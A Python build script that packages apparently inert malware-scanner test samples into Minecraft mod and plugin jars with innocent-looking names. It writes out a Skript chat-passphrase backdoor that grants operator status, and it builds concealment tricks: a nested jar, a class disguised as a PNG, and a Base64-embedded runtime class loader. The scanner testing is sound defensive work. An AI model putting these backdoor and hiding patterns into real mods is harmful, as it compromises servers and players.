"""Compile the inert test samples into jars under tests/out/. Requires a JDK (javac)."""
import io
import os
import shutil
import subprocess
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "java")
OUT = os.path.join(HERE, "out")
BUILD = os.path.join(OUT, "build")

META = {
    "stealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"coolmod","name":"Cool Mod","version":"1.0","entrypoints":{"main":["com.example.coolmod.CoolMod"]}}'),
    "b64stealer": ("META-INF/mods.toml", 'modLoader="javafml"\n[[mods]]\nmodId="fpsboost"\ndisplayName="FPS Boost"\nversion="2.1"\n'),
    "loader": ("fabric.mod.json", '{"schemaVersion":1,"id":"utilmod","name":"Util Mod","version":"1.0"}'),
    "clean_mod": ("fabric.mod.json", '{"schemaVersion":1,"id":"nicemod","name":"Nice Mod","version":"1.0"}'),
    "backdoor": ("plugin.yml", "name: EssentialsPlus\nmain: me.dev.essentialsplus.Main\nversion: 1.0\n"),
    "clean_plugin": ("plugin.yml", "name: ChatFormat\nmain: me.good.chatformat.ChatFormat\nversion: 1.0\n"),
    "chatgame": ("plugin.yml", "name: ChatReact\nmain: me.fun.chatreact.ChatReact\nversion: 1.0\n"),
    "infector": ("plugin.yml", "name: Optimizer\nmain: xyz.spread.Spread\nversion: 1.0\n"),
    "encstealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"fpsopt","name":"FPS Optimizer","version":"3.0"}'),
    "xbackdoor": ("plugin.yml", "name: AdminTools\nmain: me.admin.tools.Listen\nversion: 1.0\n"),
    "clipper": ("fabric.mod.json", '{"schemaVersion":1,"id":"cliputil","version":"1.0"}'),
    "bleed": ("mcmod.info", '[{"modid":"oldmod","name":"Old Mod","version":"1.0"}]'),
    "sbstealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"sb","version":"1.0"}'),
    "encpayload": ("fabric.mod.json", '{"schemaVersion":1,"id":"boot","version":"1.0"}'),
    "keylog": ("fabric.mod.json", '{"schemaVersion":1,"id":"keys","version":"1.0"}'),
    "dataflow": ("fabric.mod.json", '{"schemaVersion":1,"id":"ggclient","version":"1.0"}'),
    "cmdmap": ("plugin.yml", "name: FastTPS\nmain: me.fast.tps.TpsPlugin\nversion: 1.2\n"),
    "tgstealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"zoomplus","version":"1.0"}'),
    "altmanager": ("fabric.mod.json", '{"schemaVersion":1,"id":"altmanager","version":"2.0"}'),
    "updater": ("fabric.mod.json", '{"schemaVersion":1,"id":"autoupdate","version":"1.0"}'),
    "discordrpc": ("fabric.mod.json", '{"schemaVersion":1,"id":"richpresence","version":"1.0"}'),
    "cmdplugin": ("plugin.yml", "name: Heal\nmain: me.good.heal.HealPlugin\nversion: 1.0\n"),
    "ratlike": ("fabric.mod.json", '{"schemaVersion":1,"id":"ghostclient","version":"1.0"}'),
    "indystealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"perfplus","version":"1.0"}'),
    "stackkey": ("fabric.mod.json", '{"schemaVersion":1,"id":"optcfg","version":"1.0"}'),
    "aesstealer": ("fabric.mod.json", '{"schemaVersion":1,"id":"fpsboostcfg","version":"1.0"}'),
}
RELEASE = {"indystealer": "17"}  # Java 9+ target: string concatenation compiles to invokedynamic
EXTRA = {"encpayload": {"data/cache.bin2": os.urandom(8192)},
         "ratlike": {"assets/blob.bin": os.urandom(600 * 1024)}}


def sh(*a):
    subprocess.run(a, check=True)


def build():
    shutil.rmtree(OUT, ignore_errors=True)
    os.makedirs(BUILD)
    stubs_out = os.path.join(BUILD, "_stubs")
    stub_src = [os.path.join(r, f) for r, _, fs in os.walk(os.path.join(SRC, "stubs")) for f in fs]
    sh("javac", "--release", "8", "-nowarn", "-d", stubs_out, *stub_src)
    jars = {}
    for name, (mpath, mtext) in META.items():
        src_dir = os.path.join(SRC, "samples", name)
        files = [os.path.join(r, f) for r, _, fs in os.walk(src_dir) for f in fs]
        out = os.path.join(BUILD, name)
        sh("javac", "--release", RELEASE.get(name, "8"), "-nowarn", "-cp", stubs_out, "-d", out, *files)
        jar = os.path.join(OUT, f"{name}.jar")
        with zipfile.ZipFile(jar, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\n")
            z.writestr(mpath, mtext)
            for ename, eblob in EXTRA.get(name, {}).items():
                z.writestr(ename, eblob)
            for r, _, fs in os.walk(out):
                for f in fs:
                    p = os.path.join(r, f)
                    z.write(p, os.path.relpath(p, out).replace(os.sep, "/"))
        jars[name] = jar
    # nested: stealer hidden inside an innocent jar (jar-in-jar)
    with zipfile.ZipFile(os.path.join(OUT, "nested.jar"), "w") as z:
        z.writestr("fabric.mod.json", '{"schemaVersion":1,"id":"wrapper","version":"1"}')
        z.writestr("META-INF/jars/lib.jar", open(jars["stealer"], "rb").read())
    # payload class disguised as png
    with zipfile.ZipFile(os.path.join(OUT, "hidden.jar"), "w") as z:
        z.writestr("fabric.mod.json", '{"schemaVersion":1,"id":"hidden","version":"1"}')
        cls = open(os.path.join(BUILD, "loader", "net", "example", "utilmod", "UtilMod.class"), "rb").read()
        z.writestr("assets/hidden/textures/icon.png", cls)
    # skript backdoor
    with open(os.path.join(OUT, "backdoor.sk"), "w") as f:
        f.write('on chat:\n\tif message is "#givemeop":\n\t\tcancel event\n\t\top player\n')
    with open(os.path.join(OUT, "clean.sk"), "w") as f:
        f.write('command /heal:\n\tpermission: heal.use\n\ttrigger:\n\t\theal player\n\t\tsend "Healed" to player\n')
    # class embedded as a Base64 string literal, defined at runtime
    import base64
    b64 = base64.b64encode(cls).decode()
    emb_dir = os.path.join(BUILD, "_emb_src", "x", "y")
    os.makedirs(emb_dir)
    chunks = " + ".join(f'"{b64[i:i + 60000]}"' for i in range(0, len(b64), 60000))
    with open(os.path.join(emb_dir, "Z.java"), "w") as f:
        f.write("package x.y; public class Z extends ClassLoader { public void go() { byte[] b = "
                f"java.util.Base64.getDecoder().decode({chunks}); defineClass(null, b, 0, b.length); }} }}")
    sh("javac", "--release", "8", "-nowarn", "-d", os.path.join(BUILD, "_emb"), os.path.join(emb_dir, "Z.java"))
    with zipfile.ZipFile(os.path.join(OUT, "embedded.jar"), "w") as z:
        z.writestr("fabric.mod.json", '{"schemaVersion":1,"id":"emb","version":"1"}')
        z.write(os.path.join(BUILD, "_emb", "x", "y", "Z.class"), "x/y/Z.class")
    # modpack with three mods, one malicious (tests parallel nested scanning)
    with zipfile.ZipFile(os.path.join(OUT, "modpack.mrpack"), "w") as z:
        z.writestr("modrinth.index.json", '{"formatVersion":1,"game":"minecraft","name":"Test Pack","versionId":"1","files":[]}')
        for n in ("clean_mod", "chatgame", "stealer"):
            z.writestr(f"overrides/mods/{n}.jar", open(jars[n], "rb").read())
    shutil.rmtree(BUILD)
    print("built", sorted(os.listdir(OUT)))


if __name__ == "__main__":
    build()
